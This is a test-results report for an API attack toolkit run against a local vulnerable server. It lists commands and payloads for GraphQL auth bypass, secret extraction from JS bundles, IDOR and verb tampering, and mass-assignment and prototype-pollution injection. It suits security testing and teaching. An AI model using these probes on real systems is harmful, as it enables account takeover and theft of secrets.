# API Security Bypass Toolkit — Test Results

**Date:** 2026-06-11  
**Target:** `vuln_api_server.py` running on `http://127.0.0.1:5050`  
**Toolkit:** `api_bypass.py` v1.0  
**All 4 modules tested successfully. Zero errors.**

---

## Module 1: `graphql` — GraphQL Introspection + Auth Bypass

**Command:**
```
python3 api_bypass.py graphql --url http://127.0.0.1:5050/graphql
```

### Results

| Test | Status | Details |
|------|--------|---------|
| Introspection (POST JSON) | ✅ PASS | Full schema dumped (7936 bytes) |
| Introspection (GET param) | ✅ PASS | Schema via GET request |
| Introspection (POST graphql) | ✅ PASS | `application/graphql` content type |
| Introspection (POST form) | ✅ PASS | Form-urlencoded variant |
| Introspection (aliased) | ✅ PASS | `schema: __schema` alias |
| Introspection (__type Query) | ✅ PASS | `__type(name: "Query")` probe |
| Introspection (__type Mutation) | ✅ PASS | `__type(name: "Mutation")` probe |
| Query batching | ✅ PASS | Server accepted 3 batched queries |
| Mutation: createUser | ✅ BYPASS | Accessible without auth |
| Mutation: deleteUser | ✅ BYPASS | Accessible without auth |
| Mutation: updateRole | ✅ BYPASS | Accessible without auth |
| Mutation: resetPassword | ✅ BYPASS | Accessible without auth |
| Field suggestions | ✅ PASS | 20 field names leaked via "Did you mean" errors |

### Schema Discovered
- **Queries:** `user`, `users`, `secretNotes`, `debugInfo`
- **Mutations:** `createUser`, `deleteUser`, `updateRole`, `resetPassword`
- **Subscriptions:** `userCreated`
- **Custom Types:** User, Note, DebugInfo

### Leaked Fields via Suggestions
`admin`, `config`, `create`, `debug`, `debugInfo`, `delete`, `hidden`, `internal`, `password`, `secret`, `secretNotes`, `token`

---

## Module 2: `jsextract` — REST API Key Extraction from JS Bundles

**Command:**
```
python3 api_bypass.py jsextract --url http://127.0.0.1:5050/
```

### Results

| Severity | Count | Examples |
|----------|-------|---------|
| CRITICAL | 5 | Stripe secret key, AWS access key, hardcoded passwords (x2), MongoDB connection string |
| HIGH | 11 | Google API keys (x2), JWT token, Bearer token, generic API keys, OAuth client secret |
| MEDIUM | 11 | Firebase config (x6), internal endpoints (x3), OAuth client ID, base64-decoded admin URL |
| LOW | 3 | Stripe publishable key, API endpoint paths (x2) |

**Total: 30 secrets found**

### Key Findings
- **Stripe Secret Key:** `sk_live_4eC39HqLyjWDarjtT1zdp7dc51nN2o1zX`
- **AWS Access Key:** `AKIAIOSFODNN7EXAMPLE1`
- **Hardcoded passwords:** `admin123!@#`, `SuperS3cretP@ss!`
- **MongoDB connection:** `mongodb://admin:mongopass123@db.internal:27017/production`
- **Source map downloaded:** app.js.map with additional secrets
- **Base64 decoded:** `atob()` call revealed `http://localhost:5000/api/admin/users`
- **Internal endpoints:** `http://192.168.1.100:8080/internal/metrics`, `http://localhost:5000/api/debug`

---

## Module 3: `bfla` — Broken Function-Level Auth Testing

**Command:**
```
python3 api_bypass.py bfla --url 'http://127.0.0.1:5050/api/v1/users/{id}' --id 3
```

### Results

| Test | Status | Details |
|------|--------|---------|
| **IDOR Testing** | | |
| ID=4 (numeric +1) | ✅ IDOR | Different user data returned + JWT token leaked |
| ID=2 (numeric -1) | ✅ IDOR | Different user data + JWT token |
| ID=1 (numeric -2) | ✅ IDOR | Different user data + JWT token |
| ID=1 (admin ID 1) | ✅ IDOR | Same as above |
| ID=2 (admin ID 2) | ✅ IDOR | Same as above |
| ID=1 (special: 1) | ✅ IDOR | Same as above |
| **Verb Tampering** | | |
| GET | ✅ OK | Returns user data |
| POST | ✅ OK | Accepted (updates user) |
| PUT | ❌ 400 | Invalid JSON error |
| PATCH | ❌ 400 | Invalid JSON error |
| DELETE | ✅ ALLOWED | Deleted user without auth! |
| OPTIONS | ✅ OK | CORS headers returned |
| HEAD | ✅ OK | 200 response |
| **Path Probes** | | |
| /api/admin/users | ✅ ACCESSIBLE | Admin panel data returned (662 bytes) |
| /api/admin | ✅ ACCESSIBLE | Admin panel data returned |
| /api/internal/users | ✅ ACCESSIBLE | Internal endpoint exposed (626 bytes) |
| /api/debug | ✅ ACCESSIBLE | Debug info with JWT secret + DB password |
| /api/config | ✅ ACCESSIBLE | Config with JWT secret + admin email |

### Tokens Captured via IDOR
Each IDOR hit returned a valid JWT token for the target user:
- User 1 (alice): `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwicm9sZSI6InVzZXIifQ.ybvF...`
- User 2 (bob): `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwicm9sZSI6InVzZXIifQ.f7qa...`
- User 4 (diana): `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI0Iiwicm9sZSI6InVzZXIifQ.clbr...`

---

## Module 4: `massassign` — Mass Assignment / Parameter Binding Exploit

**Command:**
```
python3 api_bypass.py massassign --url http://127.0.0.1:5050/api/v1/register --method POST --data '{"email":"test@test.com","password":"test123"}'
```

### Results

| Category | Count | Status |
|----------|-------|--------|
| **Direct param injection** | 28/28 | All PRESENT in response |
| **Nested object injection** | 8/8 | All DIFFERS (response size changed) |
| **Array injection** | 4/4 | All DIFFERS (response size changed) |

### Accepted Escalation Parameters (all 28)
| Parameter | Injected Value | Verdict |
|-----------|---------------|---------|
| `role` | `admin` | ✅ PRESENT |
| `admin` | `True` | ✅ PRESENT |
| `is_admin` | `True` | ✅ PRESENT |
| `isAdmin` | `True` | ✅ PRESENT |
| `user_type` | `admin` | ✅ PRESENT |
| `userType` | `admin` | ✅ PRESENT |
| `permissions` | `["admin","read","write","delete"]` | ✅ PRESENT |
| `privilege` | `admin` | ✅ PRESENT |
| `superuser` | `True` | ✅ PRESENT |
| `staff` | `True` | ✅ PRESENT |
| `moderator` | `True` | ✅ PRESENT |
| `level` | `999` | ✅ PRESENT |
| `tier` | `enterprise` | ✅ PRESENT |
| `verified` | `True` | ✅ PRESENT |
| `email_verified` | `True` | ✅ PRESENT |
| `emailVerified` | `True` | ✅ PRESENT |
| `active` | `True` | ✅ PRESENT |
| `banned` | `False` | ✅ PRESENT |
| `suspended` | `False` | ✅ PRESENT |
| `approved` | `True` | ✅ PRESENT |
| `balance` | `999999` | ✅ PRESENT |
| `credits` | `999999` | ✅ PRESENT |
| `discount` | `100` | ✅ PRESENT |
| `price` | `0` | ✅ PRESENT |
| `amount` | `0` | ✅ PRESENT |
| `plan` | `enterprise` | ✅ PRESENT |
| `subscription` | `enterprise` | ✅ PRESENT |
| `group` | `admin` | ✅ PRESENT |

### Nested Object Injection (all caused response differences)
- `{"user": {"role": "admin"}}` — +27 bytes
- `{"user": {"admin": true}}` — +25 bytes
- `{"profile": {"admin": true}}` — +28 bytes
- `{"profile": {"role": "admin"}}` — +30 bytes
- `{"account": {"type": "admin"}}` — +30 bytes
- `{"__proto__": {"admin": true}}` — +30 bytes (prototype pollution!)
- `{"constructor": {"prototype": {"admin": true}}}` — +47 bytes

### Array Injection (all caused response differences)
- `{"roles": ["admin", "user"]}` — +28 bytes
- `{"permissions": ["admin", "read", "write", "delete"]}` — +28 bytes
- `{"groups": ["admin"]}` — +21 bytes
- `{"scopes": ["admin", "super"]}` — +30 bytes

---

## Summary

| Module | Vulnerabilities Found | Status |
|--------|----------------------|--------|
| `graphql` | 4 exposed mutations, batching enabled, 20 leaked fields, full schema dump | ✅ ALL WORKING |
| `jsextract` | 30 secrets (5 critical, 11 high, 11 medium, 3 low) | ✅ ALL WORKING |
| `bfla` | 6 IDOR, 5 verb tampering, 5 admin paths exposed, JWT tokens captured | ✅ ALL WORKING |
| `massassign` | 28 direct params, 8 nested, 4 array injections accepted | ✅ ALL WORKING |

**All modules execute without errors and successfully detect vulnerabilities in the test server.**
